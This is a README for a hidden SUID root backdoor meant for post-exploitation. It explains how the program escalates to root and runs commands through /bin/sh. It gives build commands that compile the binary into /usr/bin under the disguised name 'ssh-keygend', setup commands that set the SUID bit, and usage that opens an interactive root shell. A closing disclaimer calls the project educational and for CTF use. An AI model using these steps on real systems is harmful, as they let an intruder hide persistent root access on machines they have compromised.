# sha256_suid_backdoor

## Overview

A password-protected SUID root program. It accepts a password and a shell command as arguments. If the SHA-256 hash of the provided password matches the hardcoded target hash, the program elevates to root by `setuid(0)` and `setgid(0)` and executes the command via `/bin/sh`.

It can be used in post-exploitation, remember to replace the hash string calculated from a strong password.

## Build

Move this file to a folder similar to `/usr/bin` to hide it. However, check if the binary with target filename exists.

```bash
gcc backdoor.c -o /usr/bin/ssh-keygend
```

## Setup (as root)

```bash
chown root:root /usr/bin/ssh-keygend
chmod 4755 /usr/bin/ssh-keygend
```

## Usage

```bash
ssh-keygend <password> <command>
ssh-keygend 123123123 '/bin/sh -i' # interactive root shell
```

## Disclaimer

This project is for **educational and CTF purposes only**. Do not deploy on production systems.
